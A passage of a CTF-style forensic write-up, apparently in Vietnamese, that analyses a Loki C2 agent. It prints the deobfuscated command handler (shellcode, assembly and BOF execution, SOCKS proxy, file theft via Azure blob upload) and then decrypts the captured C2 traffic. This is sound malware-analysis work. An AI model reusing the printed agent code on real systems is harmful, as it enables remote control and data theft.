        _0x1bf8fa = await func_Split_Quoted_String(_0x56fbbe.command);
      }
      if (_0x1bf8fa[0] != "") {
        let _0x172d81;
        const _0x577cb7 = _0x1bf8fa.length > 0 ? _0x1bf8fa[1] : "";
        const _0x4cfd76 = Array.isArray(_0x1bf8fa) ? _0x1bf8fa.slice(2) : [];
        if (_0x1bf8fa[0] === "sleep") {
          if (!global.agent.sleepinterval) {
            global.agent.sleepinterval = 5;
          }
          if (global.agent.sleepinterval) {
            global.agent.sleepinterval = await numcheck(Number(_0x1bf8fa[1]), 5, 0, 900);
            global.agent.sleepjitter = await numcheck(Number(_0x1bf8fa[2]), 15, 0, 300);
            _0x172d81 = "Sleeping for " + global.agent.sleepinterval + "s with " + global.agent.sleepjitter + "% jitter.";
          } else {
            _0x172d81 = "[!] Error : global.agent.sleepinterval doesn't exist.";
          }
        } else if (_0x1bf8fa[0] === "download") {
          let _0x230db7 = _0x1bf8fa[1];
          let _0x3a986b = _0x1bf8fa[2];
          await func_Azure_Upload_File(_0x230db7, _0x3a986b);
          _0x172d81 = "Download completed";
        } else if (_0x1bf8fa[0] === "upload") {
          let _0x3936eb = _0x1bf8fa[1];
          let _0x4fe7f7 = _0x1bf8fa[2];
          await func_Azure_File_Download(_0x3936eb, _0x4fe7f7);
          _0x172d81 = "Upload completed";
        } else if (_0x1bf8fa[0] === "load") {
          const _0x2488e5 = _0x1bf8fa[1];
          if (!_0x2488e5) {
            _0x172d81 = "[!] Error: No path provided for load command";
          } else {
            global.mainWindow.webContents.send("load", _0x2488e5);
            _0x172d81 = "Load command sent";
          }
        } else if (_0x1bf8fa[0] === "scexec") {
          let _0x1400ba = _0x1bf8fa[1];
          _0x172d81 = await func_Azure_Download_Exec(_0x1400ba);
        } else if (_0x1bf8fa[0] === "assembly") {
          let _0x25c9df = _0x1bf8fa[1];
          let _0x7ee497 = _0x54c8a6.slice(22);
          _0x172d81 = await func_Azure_Assembly_Download_Exec(_0x25c9df, _0x7ee497);
        } else if (_0x1bf8fa[0] === "bof") {
          debug("[MAIN][DOTASK] argv : " + JSON.stringify(_0x1bf8fa));
          _0x172d81 = await func_Azure_BOF_Download_Exec(_0x56fbbe, _0x1bf8fa);
        } else if (_0x1bf8fa[0] === "socks") {
          let _0x5b7c0b = _0x1bf8fa[1];
          _0x172d81 = await func_spawn_socks_proxy(_0x5b7c0b);
        } else if (_0x1bf8fa[0] == "spawn") {
          debug("[MAIN][COMMAND] command: " + _0x577cb7);
          debug("[MAIN][COMMAND] args   : " + _0x4cfd76);
          _0x172d81 = await func_Spawn_Child(_0x577cb7, _0x4cfd76);
          _0x172d81 = _0x172d81.stdout;
          debug("[MAIN][COMMAND] Command Output: " + _0x172d81);
        } else if (_0x1bf8fa[0] == "scan") {
          const _0x414f71 = _0x1bf8fa[1];
          const _0x21a81f = _0x1bf8fa.find(_0x24d30d => _0x24d30d.startsWith("-p"));
          const _0x20e406 = _0x21a81f ? _0x21a81f.substring(2).split(",").map(Number) : [80, 443];
          const _0x2d96e2 = _0x414f71.includes("/");
          if (_0x2d96e2) {
            const [_0x5cfe67, _0x5d5bba] = _0x414f71.split("/");
            const _0x4d2a0a = _0x5cfe67.split(".").map(Number);
            const _0x3d188b = 1 << 32 - Number(_0x5d5bba);
            const _0x463fb0 = [];
            for (let _0x50eb40 = 0; _0x50eb40 < _0x3d188b; _0x50eb40++) {
              const _0x4fd03a = _0x4d2a0a.slice();
              _0x4fd03a[3] += _0x50eb40;
              const _0x2ccdec = _0x4fd03a.join(".");
              const _0x373161 = await func_Scan_Ports(_0x2ccdec, _0x20e406);
              _0x463fb0.push(_0x2ccdec + ": " + _0x373161.join(", "));
            }
            _0x172d81 = _0x463fb0.join("\n");
          } else {
            const _0x8a3b55 = await func_Scan_Ports(_0x414f71, _0x20e406);
            _0x172d81 = _0x414f71 + ": " + _0x8a3b55.join(", ");
          }
        } else if (_0x1bf8fa[0] == "dns") {
          _0x172d81 = await dnsHandler(_0x54c8a6);
        } else if (_0x1bf8fa[0] == "link") {
          _0x172d81 = linkHandler(_0x1bf8fa);
        } else if (_0x1bf8fa[0] == "unlink") {
          _0x172d81 = unlinkHandler(_0x1bf8fa);
        } else if (_0x1bf8fa[0] == "set") {
          if (_0x1bf8fa[1] == "scexec_path") {
            global.scexecNodePath = _0x1bf8fa[2];
            _0x172d81 = "SCEXEC Node Load Path Set to : " + global.scexecNodePath;
            debug(_0x172d81);
          } else if (_0x1bf8fa[1] == "assembly_path") {
            global.assemblyNodePath = _0x1bf8fa[2];
            _0x172d81 = "Assembly Node Load Path Set to : " + global.assemblyNodePath;
            debug(_0x172d81);
          } else if (_0x1bf8fa[1] == "bof_path") {
            global.path_coffloader = _0x1bf8fa[2];
            _0x172d81 = "BOF Node Load Path Set to : " + global.path_coffloader;
            debug(_0x172d81);
          } else {
            _0x172d81 = "SCEXEC Node Load Path Set to : " + global.scexecNodePath + "\r\nAssembly Node Load Path Set to : " + global.assemblyNodePath;
            debug(_0x172d81);
          }
        } else if (_0x1bf8fa[0] == "drives") {
          _0x172d81 = await func_Drives_List();
        } else if (_0x1bf8fa[0] == "ls") {
          let _0x13de39;
          if (typeof _0x1bf8fa[1] === "undefined") {
            _0x13de39 = ".";
          } else {
            _0x13de39 = _0x1bf8fa[1];
          }
          _0x172d81 = await ls(_0x13de39);
        } else if (_0x1bf8fa[0] == "env") {
          let _0x274160 = process.env;
          _0x172d81 = JSON.stringify(_0x274160, null, 2);
        } else if (_0x1bf8fa[0] == "cat") {
          file = _0x1bf8fa[1];
          _0x172d81 = await func_File_Read(file);
        } else if (_0x1bf8fa[0] == "pwd") {
          _0x172d81 = global.agent.cwd;
        } else if (_0x1bf8fa[0] == "cd") {
          _0x172d81 = await func_cd(_0x1bf8fa[1]);
        } else if (_0x1bf8fa[0] == "exit") {
          app.quit();
          process.exit(0);
        } else if (_0x1bf8fa[0] == "mv") {
          src = _0x1bf8fa[1];
          dest = _0x1bf8fa[2];
          _0x172d81 = await func_File_Move(src, dest);
        } else if (_0x1bf8fa[0] == "cp") {
          src = _0x1bf8fa[1];
          dest = _0x1bf8fa[2];
          _0x172d81 = await func_File_Copy(src, dest);
        }
        return _0x172d81;
      }
    }
    return "";
  } catch (_0x26a3e9) {
    debug("[MAIN][COMMAND] Error: " + _0x26a3e9 + " " + _0x26a3e9.stack);
    return "Error: " + _0x26a3e9.message + _0x26a3e9.stack;
  }
}
ipcMain.on("load-complete", (_0xddb113, _0xb8e03c) => {
  debug("[LOAD] Load operation completed: " + _0xb8e03c);
});
async function parseTask(_0x16c40f) {
  try {
    const _0x54ed50 = await func_Base64_Decode(_0x16c40f);
    if (!_0x54ed50) {
      debug("[PARSE] Failed to decode base64 task");
      return null;
    }
    const _0x29b887 = await func_Decrypt(_0x54ed50, global.agent.container.key.key, global.agent.container.key.iv);
    if (!_0x29b887) {
      debug("[PARSE] Failed to decrypt task");
      return null;
    }
    debug("[PARSE] Decrypted task: " + _0x29b887);
    const _0x235865 = JSON.parse(_0x29b887);
    const _0x4772d2 = new Task(_0x235865.outputChannel, _0x235865.command, _0x235865.uploadChannel, _0x235865.taskid);
    debug("[PARSE] Parsed task: " + JSON.stringify(_0x4772d2));
    return _0x4772d2;
  } catch (_0x2dbca0) {
    debug("[PARSE] Error parsing task: " + _0x2dbca0);
    return null;
  }
}
async function DoTask(_0x2a6225) {
  try {
    let _0xe78add = "";
    const _0x3c25be = await func_Split_Quoted_String(_0x2a6225.command);
    if (!_0x3c25be || _0x3c25be.length === 0) {
      return;
    }
    _0xe78add = await func_Command_Handler(_0x2a6225, _0x3c25be);
    if (_0xe78add) {
      _0xe78add = await func_Encrypt(_0xe78add, global.agent.container.key.key, global.agent.container.key.iv);
      _0xe78add = await func_Base64_Encode(_0xe78add);
      await send_output(global.agent.container.name, _0x2a6225.outputChannel, _0xe78add);
    }
  } catch (_0x230207) {
    debug(_0x230207 + " " + _0x230207.stack);
  }
}
async function init() {
  try {
    let _0x3adb17 = null;
    let _0x3e7dad = global.agent.container.blobs;
    debug("[INIT] Creating metaContainer " + global.agent.metaContainer);
    _0x3adb17 = await func_Container_Create(global.agent.metaContainer);
    if (_0x3adb17 === false) {
      debug("[INIT][!] Failed to create meta container : " + global.agent.metaContainer);
      return false;
    }
    debug("[INIT] Creating metaContainer blob /" + global.agent.metaContainer + "/" + global.agent.agentid);
    _0x3adb17 = await func_Blob_Create(global.agent.metaContainer, global.agent.agentid, global.agent.container.name);
    if (_0x3adb17 === false) {
      debug("[INIT][!] Failed to create meta container blob : " + global.agent.metaContainer + " " + global.agent.agentid);
      return false;
    }
    _0x3adb17 = await Blob_Set_Metadata(global.agent.metaContainer, global.agent.agentid, {
      stat: Date.now(),
      signature: await func_Base64_Encode(JSON.stringify(global.agent.container.key.key)),
      hash: await func_Base64_Encode(JSON.stringify(global.agent.container.key.iv)),
      link: global.agent.agentid
    });
    if (_0x3adb17.status != 200) {
      debug("[INIT][!] Failed to set metadata for meta container blob : " + global.agent.metaContainer + " " + global.agent.agentid);
      return false;
    }
    debug("[INIT] Creating agent container " + global.agent.container.name);
    _0x3adb17 = await func_Container_Create(global.agent.container.name);
    if (_0x3adb17 === false) {
      debug("[INIT][!] Failed to create agent container : " + global.agent.container.name);
      return false;
    }
    _0x3adb17 = await func_Blob_Create(global.agent.container.name, _0x3e7dad.in);
    if (_0x3adb17 === false) {
      debug("[INIT][!] Failed to create container blob " + global.agent.container.name + " " + _0x3e7dad.in);
      return false;
    }
    let _0x3340cd = await getSystemInfo();
    const _0x43ee62 = await func_Encrypt(JSON.stringify(_0x3340cd, null, 1), global.agent.container.key.key, global.agent.container.key.iv);
    const _0x4458a9 = await func_Base64_Encode(_0x43ee62);
    _0x3adb17 = await func_Blob_Create(global.agent.container.name, _0x3e7dad.checkin, _0x4458a9);
    if (_0x3adb17 === false) {
      debug("[INIT][!] Failed to create container blob " + global.agent.container.name + " " + _0x3e7dad.checkin);
      return false;
    }
    return true;
  } catch (_0x5e2eaa) {
    debug("[INIT][!] ERROR : \r\n" + _0x5e2eaa + "\r\n " + _0x5e2eaa.stack);
    return false;
  }
}
async function reinitializeAgent() {
  debug("[REINIT] Reinitializing agent");
  global.init = false;
  let _0x5a99fa = 0;
  while (true) {
    let _0x35a72d = await init();
    if (_0x35a72d === true) {
      debug("[REINIT] Initialization successful");
      break;
    } else {
      _0x5a99fa++;
      debug("[REINIT] Initialization failed for " + _0x5a99fa + " time, retrying in 10 seconds... ");
      await new Promise(_0xd1054b => setTimeout(_0xd1054b, 10000));
    }
  }
}
async function TaskLoop() {
  try {
    debug("[TASKLOOP] Starting task handler");
    while (true) {
      if (!global.init) {
        let _0x15dabb = await func_Blob_Read(global.agent.metaContainer, global.agent.agentid);
        debug("[TASKLOOP] func_Blob_Read response : " + JSON.stringify(_0x15dabb));
        if (_0x15dabb.status === 200) {
          if (_0x15dabb.data == global.agent.container.name) {
            debug("[TASKLOOP] Agents metaContainer global.agent.agentid " + global.agent.agentid + " is initialized with value " + _0x15dabb.data);
            global.init = true;
          }
        }
      } else {
        let _0x2df0cc = await Blob_Set_Metadata(global.agent.metaContainer, global.agent.agentid, {
          stat: Date.now(),
          signature: await func_Base64_Encode(JSON.stringify(global.agent.container.key.key)),
          hash: await func_Base64_Encode(JSON.stringify(global.agent.container.key.iv)),
          link: global.agent.agentid
        });
        if (global.mode == "link-tcp" && _0x2df0cc === false) {
          debug("[TASKLOOP] " + global.TCPServer.authenticatedClients.size + " clients authenticated.\r\n Waiting for client to connect and authenticate...");
          const _0xbbe58a = await global.TCPServer.waitForClient();
          if (_0xbbe58a) {
            debug("Client connected and authenticated successfully");
            debug("[TASKLOOP] ClientConnected : " + _0xbbe58a);
          }
        }
        if (_0x2df0cc != false) {
          if (_0x2df0cc.status != 200) {
            await reinitializeAgent();
          }
          if ((await HandleTask()) === false) {
            await reinitializeAgent();
          }
        }
      }
      if (global.agent.thissleep < 900000 && global.agent.thissleep > 888) {
        global.agent.thissleep = await getrand(global.agent.sleepinterval * 1000, global.agent.sleepjitter);
        debug("[TASKLOOP] Sleeping for " + global.agent.thissleep);
        await new Promise(_0x3f9af3 => setTimeout(_0x3f9af3, global.agent.thissleep));
      } else {
        debug("[TASKLOOP] Sleeping for default 10 seconds");
        await new Promise(_0x4bf88a => setTimeout(_0x4bf88a, 10000));
      }
    }
  } catch (_0x43b375) {
    debug(_0x43b375 + " " + _0x43b375.stack);
    await TaskLoop();
  }
}
async function HandleTask() {
  try {
    let _0x49b8a5 = await func_Blob_Read(global.agent.container.name, global.agent.container.blobs.in);
    if (_0x49b8a5.status === 200) {
      await clearBlob(global.agent.container.name, global.agent.container.blobs.in);
      if (_0x49b8a5.data && _0x49b8a5.data != null && _0x49b8a5.data != undefined && _0x49b8a5.data != "") {
        let _0x547e75 = await parseTask(_0x49b8a5.data);
        await DoTask(_0x547e75);
      }
      return true;
    } else {
      return false;
    }
  } catch (_0xb40ecf) {
    debug("[!] " + _0xb40ecf + " " + _0xb40ecf.stack);
    return false;
  }
}
```
Trong `main.js`, mỗi agent khi khởi tạo sẽ tạo một object `Container` gồm tên container và một cặp key/IV sinh ngẫu nhiên:

```javascript
class Container {
  constructor() {
    this.name = generateUUID(10);
    this.key = generateAESKey();
    ...
  }
}

function generateAESKey() {
  return {
    key: crypto.randomBytes(32),
    iv: crypto.randomBytes(16)
  };
}
```

Toàn bộ dữ liệu trao đổi với C2 được mã hoá bằng key/IV này:

```javascript
crypto.createCipheriv("aes-256-cbc", key, iv);
```

Ngoài ra code còn có hàm `generateKeyAndIV()` dùng PBKDF2, nhưng hàm này chỉ phục vụ chế độ P2P. Agent ở đây chạy `mode: "egress"` nên không dùng tới.

Vì key/IV được random lúc chạy nên không thể tính lại từ code. Tuy nhiên, để server C2 giải mã được, agent phải gửi chúng lên Azure. Ở bước INIT, agent gắn key/IV vào metadata của blob trong metaContainer:
```javascript
await Blob_Set_Metadata(global.agent.metaContainer, global.agent.agentid, {
  stat: Date.now(),
  signature: await func_Base64_Encode(JSON.stringify(global.agent.container.key.key)),
  hash: await func_Base64_Encode(JSON.stringify(global.agent.container.key.iv)),
  link: global.agent.agentid
});
```

Hàm `Blob_Set_Metadata` gửi chúng thành các header `x-ms-meta-*` trong một request PUT qua cổng 80. SAS token trong config cũng cho phép HTTP (`spr=https,http`), nên request này nằm nguyên văn trong pcap. Lọc trong Wireshark:

```plaintext
http.request.method == "PUT" && http.request.uri contains "comp=metadata"
```

Lấy được 2 header:

<img width="1282" height="1016" alt="image" src="https://github.com/user-attachments/assets/ee6ea357-f103-4707-a814-7a40d91dcba3" />

```plaintext
x-ms-meta-signature: eyJ0eXBlIjoiQnVmZmVyIiwiZGF0YSI6WzQ4LDgxLDE4OCwxNDksMTU5LDExMywxMywyMDMsMjIsOTAsODcsMTU2LDMwLDIxMiw2Myw5Miw4NiwxMjYsMzAsNTcsMzQsMjQ5LDcyLDE4NCw4NywxMzksODUsNjAsMTEzLDQzLDg0LDIxXX0=
x-ms-meta-hash:      eyJ0eXBlIjoiQnVmZmVyIiwiZGF0YSI6WzIzLDEwNSwxMzUsNzcsMjAwLDExLDI1LDExLDIzMSwxNDMsNjYsMjU0LDExMCwxNDUsMTgyLDIzMF19
```

Mình sẽ viết script ngắn để decrypt thu cặp Key với IV:
```python
import base64, json
sig = "eyJ0eXBlIjoiQnVmZmVyIiwiZGF0YSI6WzQ4LDgxLDE4OCwxNDksMTU5LDExMywxMywyMDMsMjIsOTAsODcsMTU2LDMwLDIxMiw2Myw5Miw4NiwxMjYsMzAsNTcsMzQsMjQ5LDcyLDE4NCw4NywxMzksODUsNjAsMTEzLDQzLDg0LDIxXX0"
h   = "eyJ0eXBlIjoiQnVmZmVyIiwiZGF0YSI6WzIzLDEwNSwxMzUsNzcsMjAwLDExLDI1LDExLDIzMSwxNDMsNjYsMjU0LDExMCwxNDUsMTgyLDIzMF19"
print(bytes(json.loads(base64.b64decode(sig))["data"]).hex())
print(bytes(json.loads(base64.b64decode(h))["data"]).hex())
```

```plaintext
key = 3051bc959f710dcb165a579c1ed43f5c567e1e3922f948b8578b553c712b5415
iv  = 1769874dc80b190be78f42fe6e91b6e6
```

Key 32 byte ứng với AES-256, IV 16 byte, mode CBC.

**Answer:** `aes_cbc_3051bc959f710dcb165a579c1ed43f5c567e1e3922f948b8578b553c712b5415_1769874dc80b190be78f42fe6e91b6e6`

Q4:
> What was the file name of the content that the attacker finally attempted to obtain?

Có key/IV rồi, bước tiếp theo là giải mã nội dung kênh C2 để xem attacker đã ra những lệnh gì.

### Cơ chế nhận task và trả kết quả của Loki

Đọc `main.js` đã deobfuscate, agent liên tục đọc blob `i-xxxxxxxxxxxx` trong container riêng của nó. Nếu blob có dữ liệu thì agent xoá blob rồi giải mã task:

```javascript
async function HandleTask() {
  let res = await func_Blob_Read(global.agent.container.name, global.agent.container.blobs.in);
  if (res.status === 200) {
    await clearBlob(global.agent.container.name, global.agent.container.blobs.in);
    if (res.data) {
      let task = await parseTask(res.data);
      await DoTask(task);
    }
  }
}

async function parseTask(data) {
  const hex = await func_Base64_Decode(data);
  const plain = await func_Decrypt(hex, global.agent.container.key.key, global.agent.container.key.iv);
  const t = JSON.parse(plain);
  return new Task(t.outputChannel, t.command, t.uploadChannel, t.taskid);
}
```

Kết quả thực thi lệnh được mã hoá ngược lại theo cùng cách rồi ghi vào blob `outputChannel`:

```javascript
output = await func_Encrypt(output, key, iv);   // AES-256-CBC, output dạng hex
output = await func_Base64_Encode(output);
await send_output(global.agent.container.name, task.outputChannel, output);
```

Như vậy cả task lẫn output đều có dạng:

```plaintext
base64( hex( AES-256-CBC(plaintext) ) )
```

Riêng khi attacker yêu cầu lấy file, agent đọc file, mã hoá dạng nhị phân rồi PUT thẳng lên blob qua cổng 80:

```javascript
async function func_Azure_Upload_File(filePath, blobName) {
  let buf = await func_File_Read_ToBuffer(filePath);
  let enc = await func_Encrypt(buf, key, iv);
  await func_Web_Request({
    hostname: global.agent.storageAccount,
    port: 80,
    path: "/" + global.agent.container.name + "/" + blobName + "?" + global.agent.sasToken,
    method: "PUT",
    ...
  }, enc, true);
}
```

### Trích xuất và giải mã

Vì toàn bộ giao tiếp đi qua HTTP, mình export tất cả object liên quan tới container của agent trong Wireshark: **File → Export Objects → HTTP**, lọc theo `cloud0984`, **Save All**.

<img width="1917" height="1002" alt="image" src="https://github.com/user-attachments/assets/cbc7de0b-e004-4c04-b5a1-67c539982f74" />


Sau đó giải mã hàng loạt bằng key/IV ở Q3:

```python
import base64, binascii, os, sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

KEY = bytes.fromhex("3051bc959f710dcb165a579c1ed43f5c567e1e3922f948b8578b553c712b5415")
IV  = bytes.fromhex("1769874dc80b190be78f42fe6e91b6e6")

def dec(ct):
    return unpad(AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct), 16)

for name in sorted(os.listdir(sys.argv[1])):
    data = open(os.path.join(sys.argv[1], name), "rb").read().strip()
    if not data:
        continue
    try:
        out = dec(binascii.unhexlify(base64.b64decode(data)))   # task / output
    except Exception:
        try:
            out = dec(data)                                      # file upload
        except Exception:
            continue
    print(f"===== {name} =====")
    print(out.decode("utf-8", "replace"))
```

```plaintext
python3 decrypt_loki.py blobs/
```
### Kết quả

Giải mã ra chuỗi task attacker đã gửi cho agent:

<img width="1467" height="747" alt="image" src="https://github.com/user-attachments/assets/c2648eca-a2fd-4585-8bd2-413ac98d42aa" />






